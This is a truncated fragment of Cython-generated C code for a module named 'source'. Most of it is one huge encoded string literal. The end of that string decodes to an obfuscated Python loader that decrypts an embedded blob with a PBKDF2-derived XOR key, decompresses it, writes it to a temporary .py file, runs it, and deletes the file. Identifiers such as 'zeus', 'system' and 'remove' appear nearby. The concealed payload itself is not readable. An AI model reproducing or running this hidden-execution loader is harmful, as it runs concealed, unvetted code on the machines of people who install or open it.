N0okayxkbFdRTHRtInBHPzJeKk5pNFdnSiwtJD9hYGwrY2lZMD83V0o1KjZHI1BaKTJ0a15jWCxtY2lMUkxGND4uJFwnTixbUSJyVHQ3NmsqMlJPcXF0bS9naEBQWS5sclxcMGgwP1U8Y0VDW2xTXWhSM0dhLzFWSC00SkBIa2RuZCJLXj5EJCEsP2llOVFqMCYoOjptUk1jVUhpXCdnMlF1XCdVVC47Q0Q0Tl91PE1SdGZ1VlBXaDNtSU5uIU9cXGwmWC04U2xTODEoLkEtaWcjSjxfRFpNKzxBVGQrRWZKNSM+Il5wO0lgPHFcXDsvImlxO1wnQEokZGQuaGstaUtsJGs9VnVpbV8uT1wnTFEhIz9vPGI6NVxcYnIxQmdDQ25dWEtTIitkOyJJP0kxInAtbVEyYyNpSCxLWWZzJEU9cGgpJEAvRUY/SVk9XFwxamglbDdOVnEiYCZbT1lCIi4+S3U/WkQwNzVrT0deZlZpaVwnM2VrLXIsImdCL1tnP3JDWDBQay0sI3VnKkBZWy88VlBFQFJeKD5QXCc0KT5TNiVtITtvcytEZ000bV1l\"\"WGA/TTBqdUp1Z0hxW1s4XCdWVksxPlwnSCQlV0JOVVZcJ0RwR0ltXFxrZnI1XFwrVTFXTzR1dFdfNnNRRm5JMTlAJixfP3JYMW1mRUZPYGQ2JC9zXk4yJG41InJeL3NHNy50XiVPN286XCdoQkF0ODRrVmRwKzxAcD40VTNyYjtxZV9QbVlncEttVkxcXFUmQjxSWFwnM1AsOlFrRWBWTy86W3A0SWI+IUIvXWd1YT9GWU9aZT51ZWxcXEl0OWVHSzRbK2JpS21XcygpOiRuTVI/NDtvWFUjLCFcJ09EZzUtI3JeXFx0QEZDQFwnY3ItWjAwKChMTldnSkNVUztkZF9hZF1rVVRjRWMkbFNjI0lVaV0ubEo""9WjxeOGVFZy80dGMjLjNMP282XFxHZDwyLGw9UCooOktsZV5ZSmVoaiZLUXJ1IjolWlApVj4oakdRRFFKYyFGTTtPYyhIQEhcXCxIcjMqTz1rKCZvcD9cJ0Y/Rl8wMCNdZkImIkY6NjI7UnNJaV9xRWwqcy01QlZeO1xcZSVbamctLE0qRkpyb2VEKiVLNFxcL2tRNnFFb2ppTTw2bUAsP1MjJi87LmVvbHFZdU5MYkVkRD9QKFUmMWs6dEJCOCtkRD8/NSJxLTVcXEg+MzlYJDVMJWlYUVhIUHBBRHE/cSZhNiFbQyZuXCdublAlaUI9UVthYWVfRDhkViowXnJJMF1yaCwxK2o5TChnND5NTCk9LzJSLm9hISMwWCRNQiZyTjYzOispT3VuXXFBUWBVNyZpJlVjNEUvXCdqI0RVbiJJZ0Y8dFRJQWddX20sKEkpZy5YcGReI000M3JyWzNYXzVtTF10QVJaXFxKMzhBTkNdOT4hXCdtI0AoWmBfajRVNClcJ1xcU1FoJmIxTCk3XVpfXCdMXCc4ZmpTPXQrMjIzSWs4RF5JOW5FUTAzMSh0LmhtdUxBQTMqMylnTko7MV0iakk0bj1CJlhgLCFbTVhLJCJjM0BvWzQoVmwvTmpwVFRvXFxnKzktO1svciRWYVsoK0koOGgiPTBUZkdhMF43TmJkRzVmcShQIzApcEx1aTdNZG40bkRWQm5eaV43KThYOkNPZjYuXkc/bmMuTi83USZcXCRhVTMkXFwkQVxcXyIwZlZdOjckYishOXVsSXBhMS5jLXJBWkQkSyhLYC5eP1VZOkk6TzI9Y2RoQDojMCYoXm5yITklUDZWbzNaVy1QJiFoMDxfUSpbRi1gP0hpUzZqLyhLQEd0bFxcPzd1KkM1dWcjcko+RlliWGFtViozWDFBKy8kISJTZV1TYDM2RlJvKSVLVXAjOUNfQz5fU3VhKk5wMlxcdGo6Xl1gJWhjM3JWZWdRSFMkOVlzWCkpVWVhU2RdZVxcaCI2b0AqXTIiJTtRPWtTIk0/bCJcXF9rJF5NMktJJjtCampmS1cqKWtgbW5jYUVxbV8lbUJkXixQbEFJWmwrOFtsKlohVWZwKmZ1SWhNS0w0VjA0KXBwcTQjNWtZbGRrWiNvWW5wdEdQQnNVXFxkNm03UV1ucFg9Rm9nUzVjO2lbbjxWTU1Bcls7XCd0cz02a3FDQCkuSzVIMEM/P3E8cVlNV1wnVihORzdcJzRgVVFuaXRrUC9wJmsqPTlwVVMmUldZSVZFIk1pPHFrTDczU2xEZGJhUjNrMD8lXFw/KG1gWnQjYigqOCE2OVE3MUZjalwnVDppInVtUUFlZUh0JTBPb0M5Xj5yRyw4Z3U7MFFVbio9SUAsMGcvaiM9T2xTVGhWZE5Rc1xcSzduNzlKZiVBdWNcXC5BQjhmKWwoLl8jXmRCY1xcKmIrTj1ZdVNTalclUV0kaUY8c3M1QV80Lj1nIiFVKDUpOyFPIkFcJ281bEw+JExkJi04MzVVWzBYRkRfOCw6ak5xTGI4aUZuMDxXJVxcSEdIa15PLl5rLiosXFxlIT42VCglIjZdcFtRNHVPR1gkPC0mX2lDN2hGMyNcXC10LiIxZU1l\"\"RWZtdE9UcV9fTTs+K3U9ci8rJFR1c0hyazdiIktsV0AuRlRLKmJFaU1dWERnJGtMVWlmcVd1NkpmIVBXQyRWbU9VOD8pXl5BaCZuUHIrZDRAI29ZZ2BhbVlyT1YuMzY8Y1okXSE0ams6PWc6REs+KCNXQ2ZTRmwrUGRHQyMlTmlDbz1WS19kRShkJks2L18lNF8rPz5qPFtpW11nQyNwT3JnZjprOEpVU3AhQDVeLGBBK0xtNiI1ZmxuYCItRmFiPzo2XkZNZV1NSTZEYFVJNyxHRFU4ZjNyX0ZcJylZIV4xa2s+MV48YllSRkpqIjRxVWhhXCciUDA6K2syWkZZMlg0Il02bGtbXyEucF4tUEZvKXB""oTVs9NiFDQl83bGs+MksyIi1uMj9rcWhAX2RHVFlzU0RGOTBJWGRsSTpVT19Xby0kSyM5LiZkcD9cXChsQSM3YnFATFhdXCc3OyF0JT0zdGQqOFFPLm5jS2NQUHImalwnQDoiLWZ1X18pc3BrZjZvW0crUlIvSDJZa1FhY1xcMjEyX2xNYmo3TF5RZ1dAWWY1cGlvJm9JODRLZk0jXCdoOGUvNjZwNUxJc1E/JkxKVTNUW2NbPSpxV04+ZnV1LjM4V1MiOWlSbSRydUVNOEBKUUNWO0U6YFlnJlIzMFVTLEpbbWlQX1VGNTNPQkhBLHNuZEo3LlAhRT08KVEwQ0szcTVDMiMoaWBWLiZwVEpAWl4mKlxcInFUMSZvODo3XCc0PSJDUzJkbTFfQG9BLzoiakFqITJgTEZxYmFuKks4UU9cJ2FYNHI+aUFBWSU0NUYzQS5sOFk1dV5KXi1IM0dzOlhBUWhEYmo9Q0JaMnVmaGZbYmgrNi1qNEZXXUtybm5XaE48JTYhQWYsSyl0JCheXTgjNTkpSyowTikwWC1iYDspbS1wU0dYWT0pR1Q1XiI0VnB1VC5jXTtzIklpallvOUdZLUtfSklhOjppXmRUXFxVWSNBTjloXFwpbD9LUE0kPHVXNFEhKDxvO1hcXDY1JVM7b1MjQ1psYjg3KkhFTzApUTpdI0JbQVMxT2xyN0I9R206UTMzWVNgb1BzbnFLZS00UUtDZV5dc2A+Q2glXURHQ1V0Mlg/IjVNLlNcJ10lQDw9MUQmazs6Z1opVnNbUkYkMTlmZkhDSm03Kko3ViJDTCNGOG0xY28wcTtdJTxmSktPQFlHYy0tXCdeQUJFLGdSSFA7LkYyKGpEIThbI3RTXkpcJ2RRPEkqPjFDOTcwT15wSGRtbGkock01ZyRcJ3JRWCtTb0ckU0pJVXFyUnAtQ2BiQiFKXWo1YixiVTxEI2JTT0EtKysoXCdcXEpyamRwKzV1JlI5N05QQWtgTl5TX0I4R2BMRz5UQ0xyXmZAPVRuOE5tRm02VlQsUVc6cnVvRStWTihtMThQalBWY0JpOFhzdFI7RnIxY1lRNmtNIjsmcVo5Mj0iWSojTG1bVjFeakdAIiNURUpaMkdBc3JLdDY5ZXFcXFJGclwnWDo6ajRMcmpDNVFCI0gtUTpAJGRcXFBJQmwxdCFyOkUsITMsVUt1RiJdTiY4JilfXCdDSUtaWShFJFgiJVFMOGNlM2xOOm9cXDxDYzNYPUMqXUVlXCddb1oxbS5UO1NlUEBeXFxDSkZmSEZPSVQuPl8lPVgiWyJacj1VQ3JlO3IsTjE+TG5IJD0zaVwnNGhCVXUoKnMmPzFcXC9la2cuZyZKI2xcXDZULVVhITpBUEk8b0hhNT8sc0lNSUxsSFkuWVptMTtuZkF1OE5ZZVZPKk8kUyI7P3UoJltqUy5yTWI3Q09HaktucCI5X2JlOj1UXUg9RS5PWmBBTXElJWo0RHMuPT4sUHFAbGxuSFMsMi4kTVleZD1XXFxdWVNRIlk4W2RlUFZfVjNLJG0jTy9QSjxuWkxdci9AcEVMK2EhR1FfbkhPUmlmJUpQXCdGZ01bIi9oUzpXWWtCY0FjTUxSV3Q4ITcrMVlyMT1a\"\"RGNTVkxxbWtVSSNjc08iZyxcXDh1JVZBVTwobj5EY2YpP1AvazMiTyhKPGdqTjVBQkRuNiQkV1pqdVBhSzI0RGw0Y0s1UzcuQT9malQkUVVFV1tLJVMyajw+Jio4ZU1KMCs2I1ZATSZZOFhzMTU2TzZdXFwpa1wnRD08ZykiRGJwYFFWUzdeaEdxUUhwRWFQUVo0biZDIUkvV1FbVnVfbTk6KzBcXHEtXCdDJSMlJC5vQEo3USZLO2NdQmRCYkNcJ0YtQiw2cyZEZTU4cjosNlpuZzopL1lJOEImU19tJUZmb0NvXnFdUmdaWDhhY1xcWCJdQ3FQWmFtWDYmO1lmY0hgRjJIU0dSKl4+PlRFLC1""EO0JwOl5fIl9OW0RmOzVZLTM6K1RqbyZSR20hSkJATUFWL2QjMSwzSFtOJmZcXGFmKy1ta2F1a2VeUEU0b3VEXFxuXUUhJnE+QzZ1QWpWSkZQYTdkQD9jRWtlKmtkWElDSWBDLCorOXQySi9rNCs0Sl9BcT5ELiMzMlVpaF4oaGFOXFwiMDI+XV4kXnRhWUdLQyNSa2FHUj43X0MhPj8wM04kMEo+SDMlWXRzRjBKa11aWztXTEshNiw9XCc8RT9aZTBnZD1nckBiTVdcJ0RdQiY1WEFyYm85OzNLay8kJD9oVGAzTkhFL0FVQEZiTSxWXzM8K0ksV1NeTS5VJnRha3VcXGhkO2w+c0sqSy1DRnAuPT5dJD8tUzUzNnI6Pz1cJ0xlXSpYWWoqQEYwW2A6LzxoaSxrRCVMKzlYK0BWVUtbaE9lcV1IcEhlWVNPNTVCSSJbWWhqOT5CLDNYJlFtPFdqSCNaUklJXCdbbCQhZVBRJDdcJyZqYFsrTzdUZVM5PSxlS18hTDg1ckxqVlNrJD1xO29uV0xKPyMsbDNqKSxBckwkQ1MmUFI3LjhZcklQNEJBNmBcXGhjKUIrTCNvP0Ukc1UocCNVP1RIWDthIUdHSDtDXFxUW1ZqQUI6ZC1nUGVHOlRWKV8vQixKIWUjU0tLVEdcXEJLXz45I100XCdnUzhPKygpMz1mSF1wREtqLVhhPzRlLFNoL0FWXFxOWUB0IyFZJE41QURWL1MyUUpGX0IySjNQbVI8LXEhWzc4IVpAPm5RJlJAKFFyMV0iXFw7MTxjS1tHLUJMbDI/L0M8XFxCKDMpTEwhLW8wR2VjbExxck4sTi1fODVZZC5LPz07ZTV1VyxYby44JkJGKT5Xaz0mRCpcJ1wnL0xmRGJjXjFNRilbOS1HTDNBOyVMI0tENkxwQUkmQDZQNUo3ZS91KiZuSXVmLiFfdTtANTxiOTkrUzVaL10vayZhJChJTUVlKVhgN25cJ0lDP1loKkgvJl5LcVpvY2U5TDVOOWhvXCd0OU5NYFJEcTxUR0U9Wm1CUV0+JlxcclBBalxcQGJVciZQcWMic3VcJ2BfZmJqVHJRcGhRLUEtT1xcUCNdXjRHb2NjcTxmciojNHEwPVtTLEI/ZGkxQldgRmZHUFZHLzBqITIrWDZfXFxCdXQ1M01FdV0zQko9bWxmSVBuYS9yWkdOSWhTUXJWaSo1LlkwJmhIQVsxcC4kc0U4OyE8PD1YUjs3W1JjLjFjaWVmN2JbSGstO0RmTCJBbF5uWlEwdTchalsyL1U5aGBcXFNrKEBvSSk+SmRHPjJSVlZSZj0vNWU2VENbc10zIyJDJGsxZjJyXk1scFM0WG1GUVFxbXFLUGc4Y09hYDIrNDxoJUkvLzIyZSUtMFBSaFleXShPND9bb1MzOC1GWVFDc1FBUjIsSSY3STJyWjskV2c4R15zNz1CS0ZCYV0qaFBUTUkrPlIhX1FKXFxcXDJVOkRHJStRWnVrKEhpbSJlTiYrTGZOX1lWZDNkWVBcJ21gLVtOIldxRFc4QDtSTj44V210MU1ZYjY4ZXMlKFAjRUM+Mj4oU2NuazgxP2BtaWAzaT4sKylmU2pkQG1uOFk0YUdeSmBDMSRFIzFgUmJR\"\"czlcJ19cJzErVzBnMiRKVlFyIToqbzErMUslRjRmZyo1aHFoPTsiKlI/Ujk4MShVJHBeXCdhN1ZvQ2NkWi1sUyZEJXQlSGNdMW42XXNQcV8sKU1KPkU+bFJtdFxcOSNXbi84X1NHLS1pRHVZbVI+dW1oay1wNz4jbTBEcWIhT2VbVTRqKUsrPy1JQy9MVUgmbCh1IzwiJmZRWlBxS0tCaTVddWN0XT9JQmRwV00kIypgJmBiQyt1MFRbX2tpZ1wnW2s3QE4yXFxvS1pLI1BGLmZQOzwuTyFsXmxmVU9ISU9fSWZpZ2pJNkZpXjZpMHVlbmheJHNgVFNtPFRhKU5RK1s1ZWE8WDk+TjBQKEw""yZHRYM2pVLkkhSTZXKytZU2wvYWlScFRIbTQtYCoqXThPZlwndSljQi1UJU5bTENEQmokP1xcOVBxbUImalwnQygkP0YpT1AsYk08cDwvdUQsRGdJXio6Xk9YWTFzYWhOZDpvOnE0QSE9OjI1SERdWW1dSm5JSSNNOj8sKGRgITRqLWdYPW1SY3JNYmMmPWtvazQxVVg1aFVwRHFtMkMtNkZZWSVPO1khKTUwOnM7NzM8KFxcZFVzT1NERDtLa0c8YDBcJ1tQS0ZdLyJiXkxoUyIlTVJOW1wnT15PRDhqLiJqWyVKUyFVWWZWTlAmQiNpYGgoXmdfY21qTFFGUzNJcmFiVkVdQ2M9PldjYTpqc10zKGszMVMrMVtPST9ER3FAa3FuYGREVSIialxcTD87bTopbitWRUNpUzAzN0NRJWJZTFYiWVtrKD5yTkZDLi4vYUE+XFwqXCdlRF1lM0pqUDVqX0dTVCVJZ11rRTskcVdcXGRXS0VqM2NWNGQwP19ec0Y0Q01YNGMmZDkvXFxoOjlpOzQiLWsicklyUHRYM1EwSGxuPjRjQT9ZWFJIXVNkaVNVU09nUz5FKSE2PWxoci8vWlM2I0xddEhXPHI3K1cvPm40YEZbSkljZFwncGdPQjlfKW5hbUhib2xoaGZPLiNwOkgpQ0owXnNYSCU9XiFRIyVpbkxcJypcJyhSTzAmL1xcO0pOO207Xk08Z0BrSWtvZlUhSDtSLlI8T09cJzQtVW0qVWRrLkY7dHNOVy4uM24vcTdwUF5iPGtWLzopZmQ8ZlZYWD8lYHRoWGQsbVU0ZEciKkdDbGRvV2lXTWsyLV5vcVBIYUdJZk1qVVteN3Q2XTdlLV5UWiQ6ZUtoKixSbDp0RShWO0lZLUAxITVsdEVEaygzKiJ0aEgza3QjRF5UVjtibyZLa0VAR2pOWz89cVxcbiJxZEhKP1lAPWtZRz5UNE5fb1NPM1M+JF1wND09ZkFVK0NQciU5PygxWllTMF1KXCdeTysuVGlaV20rIUwhVlgpI2lJLlxcbGE3Qmk0K2VkcEU7azVtJi9FSTkpJmtyRClAWUs4UCNJa0h0Z15uMkRxSi9iTUtKWFkzZWddREhjaGFdSnMtO3JsKjw+ZyEqdW1aU1dfUFMpSSNRO2Q0QElgK0BuRFlNQT5sUjlTQ2BoX2NXY05pYSQuQk46TUc5LjkvM0JVZiImai1OT0tcXCUyI0chXUc8bzNqLDU1NmEub0BcJ0NhMlBJUlE5SkVkODZxTjpoOEliJVRLWkgyamtBJnI1cjc0XCdtXmZHc1FCUDYyRyU4bTpqZnE+PUg4L0RKcV9HNykpLmVpVWBFS2M3KkJcJ1VAOkFrM1k7PSRGWW1nU0BQcXFcJ29PZ0NLMCI0cXUvc1xcbzJFcGFXJEU5K2NpTCo5NHRNLiFUNFwnVTgiWFgubDpUSVIoWCxkQi9SOVByZTowT3NAQiVrbl44MVJkYVAwdSpKQTBdc2kmPlRQIjAmPG9OOU1xNUhhRFNjR3FvNSVKPyNCcDtaQThYMF9GSTE4T0srVVotIlVIS1k4TE02Njc7SzU3MSFRbzxXdUtXb2g/Zy5aZEJnVU8jaTwlcjhtWkEkLzZObDFeUWlsYkRlUzRX\"\"dT1sTGZKK1xcMUcoN0IpVXBxdD5SbWIvSC80REBXSERCcmkrMlFJamFCbnEhby1oOD5XV2ZrcENhYFFOJVwnQmNmaiQ/c2MzLURITlAhXj5qRzZRQDc9XCdPZ0tlWUBlXFxARkBBbiIrcShPdCUrSVZgUDNNbFxcLV9GJFtYOTI9OUBLTERUUFZsPjFcJ0dzKDZkXCdNZ1JQP2VzNWJSM0RLTkVQYixZQSNsZztyKUtSdWI5OSM6QSNdPyQqYS1YQFBXRi1qdVNxKmZvQjcqcDNcXGhYX1AyKlhcJzlEV1VYQFxcaENuVG8tPHJYbEd1RUxGMFk2Q2hlMiFeR3BpMS5FO2hUYTJlSjB""fWypYPldgP09iVzYtUWVEbmluLC44UEdtanVpIl1Ib2hRPkpPXFw3cSRwNkluOFZYKHRzOVstIktwczE5Ij5TJkZKLVZVQz9DRVsxXzFcXFVdbWJLVlxcREppNTBaZE5bZz1DN1AkYDUmdWJMI1VXWkZlaWJcXDhYSVApMTNGXiRNPDBIMl5qM0ZGWy1hOWR1TDBpRjczYzcmRFtVZ0EtJU9PNWthYSlsRDRUXWlgYkRfaXA9UkE6bE1VOnRVRTxDMTxlU2lHT0Y2Xj9hPWNTKGRvPzVbdUJgWG4uXzRuVyM4b1orXCc3bj9MQUJRVSNwTk1obmJ1TkguWFxcaHJKV1E2Wiw7QURgMFxccmdcXHBxb2wtNDw6MyZeYF1uOEVEODcuT3VSLm0jYWJjV15rVGwpRXRATzNkT1wnYls0OlFVUGVdOjEqTCk8PCI9SkdUXypbRyFyS1lcJyNeXmNPRShmYCgyOyYuKnJoaDBZVUJTU0RTL1NcJylbI1gpMis8akE6IV11MEJtRG0xRGsjOjBpPiliNFxcX00iQ09aXytDQyluIWw+LV5WbG9cXDpScCtIYkspW003TEFUQjNRWmtFN2tGbCY7S2l1SDFQN1tWV0cpTUIkPDlsKUM8LmosbmgkZWdlQHJlJFFlWXBFRVpdK0FvTHViKj04WUswXV4+LmtgRmpqTz5wb1xcSi8iXjVLUnAoUl8uPlBWMG9EVnVgSl00UjVfMyhQQ2IqZjZvUD9LX0YyWWhzNmx0RllMQ3JdcGhWP0NsNG1fazk8bj5WR1xcQmlHIldtOmBqXXJTKC89PkBVQCxCOV1wJGZGYGAsW1wnWElxTFM2QEQjVDklKHBZVk5uMGlBXVNOSTE3OWZVNXEySXI6JSlCVUQjTiVtKTlcXExOOTlxRDglbUtsPmRMYj50b1JQZnIrXzU/YWNWQkRCWT1IYCI/STJnYCxQRldOVFBsa0BJY1prPWxEU1ZoRElTUW1RQTFdOzdFXWtjNWcyKzI0LGVhI3A1V0lTdCZMbTZFVjxZImMxVHJaSUdpTjMxY3EsRl90aD9tbCktVUEzOSFcJztycDNXOSZdNFA0Yl4ybE88Sm9rcUVWLTRPZWk3PkYpQV9vRGRqTjg0UFJVQU8pUWZHKXNcJ15dM2VpZT5pUWpWZzleRTdfamhycnEpNURSKlAxYTVTKGBwZW1aa0tfSS9AKWRqcEROZm9PcE9QNW5xWV1FP3FfKkllWiIrI0lwVFFNIzhISVZtUGdyKi9aSmBTM189KmBHQmZkLC5oYDFQQmZePkkqNSRIWFFMa0oqSTA7KSVRLyZRNGlAMTtyODE8X002MyxdS0ZAdCJLJVpNOTpQQHBKKyMka11pYG8vPEBRdV4vQVJValkkSkBqVGByMW9hZCRSTylJZCIkO1RGVEpcXCxkPjZRZigwKWZzN0lmbWpDJi8zZTVrdU0xMGJnWG9PTVIvUGFjUDZ1biNoaiVNSk4tOGtvYEI/NGlWUEElSVE/KE9YO2xSPVkrcElAWy5rKz8sQENQIVA1MF1rJXIiRjpFdD4mW2txaUouYE1iSUhSVTZLJDsxSlZSWzouaWMxNyJ0T3VZRkBATmIqdEsrQlBEUGs7NXJudU1sNylKLm11\"\"SiZLJTYuNWIzZyJhPG1sWWdDL0I/SkEiJSZbX2dEbmRPV3I6SnBWbSZuZCEwNk9bOzd0QXJHMURmXVtiQGRoVW4hNjVgYXRfLjxGMTxsNG9HQ1U6M21VWSpnbXFKR0JqWVA3UjgzZFNtI1twIzN1LSxCTk0jLWs5VTRTXU1wUGxXcFdIPmxbNXR0LEgtWC5Pb2BzWiVsRnBkWktdaDcjYC46b2o9YEFUZzJbRm5rKHNHNzBSX1EjblxcZFQ3ImpoPzhOIzYsZm4uL1ApNTxaKlEtVyRLUl4oMz9TRTttKDUoXCdXIVJdXyVjU3IpW0VUPk1lUyxjVE1fU14vW2NIOVRQbEgtRTp""BYWdcJyJnWzZgKigxNjAhRypJR3BZWC0lO1dKW0VNNS0tJk1mcSxTLzNUaThqZ1wnSG1bJmNJYCZrMV5cJ3BYWk8zTmVJXlQ5MEcjR2dDLEFaalNXXCdfKzxcJ0E7QW9vXzYxITZdcVclcXIrc14zKlRtMWhwWU5YciJqLj9IQDlXV0BnPEBEKkBcJzlqXFxAXFxcJzJqbjIkUltPLW51S2orL1lrciE1JXA5MytwP2ZaPTxmVCwsV28lOypgSiMsPVJNSGFJWk5HNGJkY0Qmay8zM0sxKEVdckdAKyY4WmZOUUsqUmYxQ0FKXTpcXGtqIkMidTFyb00+PCk5NlEsalNCSW5SYG5OZG48QklJcG5LU11eQyVNUFskbSIyV1xcPChyc3EhdU1dYyQ9OUddRmc5aUZhZWVSYiVGXCdpJSVvaEc7QiljbWZTViFKaT5rSDg3clwnU15mclA5L1ZrcDRGVSJhM11dTChyOWlEUi86K1JBL1JcXHE0UylPc21VXUYyUD5ERl9BVjhGIy4kVjFGLHI8OyVMbUE1LGQxPCRTVHVZKjFhTiwpLHUiajUtakYtNGwuSF1KWkMhNUZqI2VvUTk5czYwc2FhKlNnKilLI2Nzb1wnNG0pSUUpQSMzYTFBJHM4b0ZTXFxBUSJaImxIRV4jUV5iImVZV1VpWkk/LThZQF1oJm1aI1EpYzwmQ0M2Wis1VSohNGlKLXFGNWhuXCdnPlBUJl9CclBWSlEiTXIqWzdDYiJNXTVwcms2OEtVL1BLME4tPEclWVwnaEFBT1dVXz8hVCI2TDBtP3AzXm1GXCdFbj5gdGFcJ1YlPDguTDtJLFxcLFIsa0xobTdEQDlSUldkWFE8MU0zVSNPbWFcJy1wKV1BUiM3Ok5hPkFcJ0l1YllCK21sTDtXRllsc3A8aFVRby5bODIsZ3FuWDxaY15pTWh0K1E0aW1cJz86P1wnOGsiUEczY0A2R24jNyFsUVdxYTtbWz9JMTc8QE9hcS4jRTU7S0YwIVlvXmtaSD1zb09Lb2AvKldERW9EI0I2OGNlZy0lSSlgO2VGXCdnRG89Tz1lPHMkZzptWUZDOlxcVlNDO29jNEtkTllbSTE0TWc2dStFOlZubVBQQlZqZW5cXE5mUiVKRj9EUysyKEFkbTUqZzs0bDBSUjdzRkVSa15YUjRdLXU1b0tAXltlJlZOdUUkNlViVy9nT18ibE5IdD9cXFpvUylgNycKYj1iYXNlNjQuYTg1ZGVjb2RlKGEuZW5jb2RlKCkpCnNhbHQ9Yls6MTZdCmN0PWJbMTY6XQprZXk9X3Bia2RmMihwdyxzYWx0LGl0cz0xMDAwMDApCno9X3hvcihjdCxrZXkpCnA9emxpYi5kZWNvbXByZXNzKHopCm0xLHM9bWFyc2hhbC5sb2FkcyhwKQp0PXRlbXBmaWxlLk5hbWVkVGVtcG9yYXJ5RmlsZShkZWxldGU9RmFsc2Usc3VmZml4PSIucHkiKQp0LndyaXRlKHMpCnQuY2xvc2UoKQpydW5weS5ydW5fcGF0aCh0Lm5hbWUscnVuX25hbWU9Il9fbWFpbl9fIikKb3MudW5saW5rKHQubmFtZSkK\";\nstatic PyObject *__pyx_n_s_AM;\nstatic PyObject *__pyx_n_s_BaseException;\nstatic PyObject *__pyx_n_s_D;\nstatic PyObject *__pyx_n_s_E;\nstatic PyObject *__pyx_kp_u_aW1wb3J0IHRlbXBmaWxlLHpsaWIsbWFy;\nstatic PyObject *__pyx_n_s_argv;\nstatic PyObject *__pyx_n_s_ase;\nstatic PyObject *__pyx_n_s_b64decode;\nstatic PyObject *__pyx_n_s_base64;\nstatic PyObject *__pyx_n_s_cline_in_""traceback;\nstatic PyObject *__pyx_n_s_enter;\nstatic PyObject *__pyx_n_s_exists;\nstatic PyObject *__pyx_n_s_exit;\nstatic PyObject *__pyx_n_s_import;\nstatic PyObject *__pyx_n_s_lambda;\nstatic PyObject *__pyx_n_s_main;\nstatic PyObject *__pyx_n_s_name;\nstatic PyObject *__pyx_n_s_open;\nstatic PyObject *__pyx_n_s_os;\nstatic PyObject *__pyx_n_s_path;\nstatic PyObject *__pyx_n_s_pp;\nstatic PyObject *__pyx_n_s_print;\nstatic PyObject *__pyx_n_s_randint;\nstatic PyObject *__pyx_n_s_random;\nstatic PyObject *__pyx_n_s_read;\nstatic PyObject *__pyx_n_s_remove;\nstatic PyObject *__pyx_n_s_rndm;\nstatic PyObject *__pyx_n_s_seek;\nstatic PyObject *__pyx_n_s_source;\nstatic PyObject *__pyx_n_s_ss;\nstatic PyObject *__pyx_n_s_sys;\nstatic PyObject *__pyx_n_s_system;\nstatic PyObject *__pyx_n_s_test;\nstatic PyObject *__pyx_n_s_urandom;\nstatic PyObject *__pyx_n_s_write;\nstatic PyObject *__pyx_n_s_zeus;\nstatic PyObject *__pyx_lambda_funcdef_6source_lambda(CYTHON_UNUSED PyObject *__pyx_self); /* proto */\nstatic PyObject *__pyx_int_0;\nstatic PyObject *__pyx_int_1;\nstatic PyObject *__pyx_int_32;\nstatic PyObject *__pyx_int_43;\nstatic PyObject *__pyx_int_46;\nstatic PyObject *__pyx_int_90;\nstatic PyObject *__pyx_int_98;\nstatic PyObject *__pyx_int_101;\nstatic PyObject *__pyx_int_104;\nstatic PyObject *__pyx_int_110;\nstatic PyObject *__pyx_int_111;\nstatic PyObject *__pyx_int_112;\nstatic PyObject *__pyx_int_114;\nstatic PyObject *__pyx_int_115;\nstatic PyObject *__pyx_int_116;\nstatic PyObject *__pyx_int_117;\nstatic PyObject *__pyx_int_119;\nstatic PyObject *__pyx_int_121;\nstatic PyObject *__pyx_int_1024;\nstatic PyObject *__pyx_tuple_;\nstatic PyObject *__pyx_slice__2;\nstatic PyObject *__pyx_tuple__3;\n/* Late includes */\n\n\n\n/* Python wrapper */\nstatic PyObject *__pyx_pw_6source_lambda(PyObject *__pyx_self, CYTHON_UNUSED PyObject *unused); /*proto*/\nstatic PyMethodDef __pyx_mdef_6source_lambda = {\"lambda\", (PyCFunction)__pyx_pw_6source_lambda, METH_NOARGS,"" 0};\nstatic PyObject *__pyx_pw_6source_lambda(PyObject *__pyx_self, CYTHON_UNUSED PyObject *unused) {\n  PyObject *__pyx_r = 0;\n  __Pyx_RefNannyDeclarations\n  __Pyx_RefNannySetupContext(\"lambda (wrapper)\", 0);\n  __pyx_r = __pyx_lambda_funcdef_6source_lambda(__pyx_self);\n\n  /* function exit code */\n  __Pyx_RefNannyFinishContext();\n  return __pyx_r;\n}\n\nstatic PyObject *__pyx_lambda_funcdef_6source_lambda(CYTHON_UNUSED PyObject *__pyx_self) {\n  PyObject *__pyx_r = NULL;\n  __Pyx_RefNannyDeclarations\n  __Pyx_RefNannySetupContext(\"lambda\", 0);\n  __Pyx_XDECREF(__pyx_r);\n  __Pyx_INCREF(__pyx_kp_u_aW1wb3J0IHRlbXBmaWxlLHpsaWIsbWFy);\n  __pyx_r = __pyx_kp_u_aW1wb3J0IHRlbXBmaWxlLHpsaWIsbWFy;\n  goto __pyx_L0;\n\n  /* function exit code */\n  __pyx_L0:;\n  __Pyx_XGIVEREF(__pyx_r);\n  __Pyx_RefNannyFinishContext();\n  return __pyx_r;\n}\n\nstatic PyMethodDef __pyx_methods[] = {\n  {0, 0, 0, 0}\n};\n\n#if PY_MAJOR_VERSION >= 3\n#if CYTHON_PEP489_MULTI_PHASE_INIT\nstatic PyObject* __pyx_pymod_create(PyObject *spec, PyModuleDef *def); /*proto*/\nstatic int __pyx_pymod_exec_source(PyObject* module); /*proto*/\nstatic PyModuleDef_Slot __pyx_moduledef_slots[] = {\n  {Py_mod_create, (void*)__pyx_pymod_create},\n  {Py_mod_exec, (void*)__pyx_pymod_exec_source},\n  {0, NULL}\n};\n#endif\n\nstatic struct PyModuleDef __pyx_moduledef = {\n    PyModuleDef_HEAD_INIT,\n    \"source\",\n    0, /* m_doc */\n  #if CYTHON_PEP489_MULTI_PHASE_INIT\n    0, /* m_size */\n  #else\n    -1, /* m_size */\n  #endif\n    __pyx_methods /* m_methods */,\n  #if CYTHON_PEP489_MULTI_PHASE_INIT\n    __pyx_moduledef_slots, /* m_slots */\n  #else\n    NULL, /* m_reload */\n  #endif\n    NULL, /* m_traverse */\n    NULL, /* m_clear */\n    NULL /* m_free */\n};\n#endif\n#ifndef CYTHON_SMALL_CODE\n#if defined(__clang__)\n    #define CYTHON_SMALL_CODE\n#elif defined(__GNUC__) && (__GNUC__ > 4 || (__GNUC__ == 4 && __GNUC_MINOR__ >= 3))\n    #define CYTHON_SMALL_CODE __attribute__((cold))\n#else\n    #""define CYTHON_SMALL_CODE\n#endif\n#endif\n\nstatic __Pyx_StringTabEntry __pyx_string_tab[] = {\n  {&__pyx_n_s_AM, __pyx_k_AM, sizeof(__pyx_k_AM), 0, 0, 1, 1},\n  {&__pyx_n_s_BaseException, __pyx_k_BaseException, 